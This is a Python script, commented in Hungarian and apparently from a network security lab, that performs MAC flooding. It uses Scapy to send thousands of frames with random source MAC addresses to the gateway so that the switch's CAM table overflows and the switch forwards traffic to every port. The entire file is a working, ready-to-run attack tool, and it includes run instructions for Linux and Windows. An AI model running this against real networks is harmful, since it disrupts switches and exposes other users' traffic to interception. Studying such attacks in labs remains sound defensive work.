#!/usr/bin/env python3
r"""MAC flooding: véletlen forrás-MAC-okkal tölti a CAM-táblát.

A keretek cél-MAC-e a gateway unicast MAC-e (alapértelmezés: ARP-feloldás),
így a switch csak akkor küldi őket minden portra, ha a CAM megtelt.
Broadcast cél esetén a switch úgyis minden portra továbbítana, ezért az
önmagában nem bizonyítaná a hub-módot.

Futtatás (Linux/macOS): sudo python mac_flood.py eth0 10000 [gateway_mac]
Futtatás (Windows): emelt szintű PowerShellben
  & .\.venv\Scripts\python.exe attacker\mac_flood.py "Ethernet" 10000 [gateway_mac]

Az interfész első argumentuma opcionális: megadás nélkül a szkript az első
nem-loopback interfészt választja (eth0 / en0 / Ethernet).
"""
import random, sys
from scapy.all import Ether, IP, UDP, sendp, conf

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges, gateway_mac

GATEWAY_IP = "172.16.10.1"
ATTACKER_IP = "172.16.10.66"


def rand_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.getrandbits(8) for _ in range(5))


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 10000
    conf.iface = iface
    dst_mac = sys.argv[3] if len(sys.argv) > 3 else gateway_mac(GATEWAY_IP)
    if not dst_mac:
        print("[HIBA] Nem sikerült feloldani a gateway MAC-ét. Add meg 3. argumentumként: "
              "python mac_flood.py <iface> 10000 <gateway-mac>", file=sys.stderr)
        sys.exit(1)
    print(f"[*] MAC flood indul: {count} keret a(z) {iface}-n, cél MAC: {dst_mac} ...")
    for i in range(count):
        sendp(Ether(src=rand_mac(), dst=dst_mac) /
              IP(src=ATTACKER_IP, dst=GATEWAY_IP) / UDP(dport=9), verbose=0)
        if (i + 1) % 1000 == 0:
            print(f"[+] elküldve: {i + 1}")
    print("[!] Kész. Nézd: 'show mac address-table count' a switchen.")


if __name__ == "__main__":
    main()
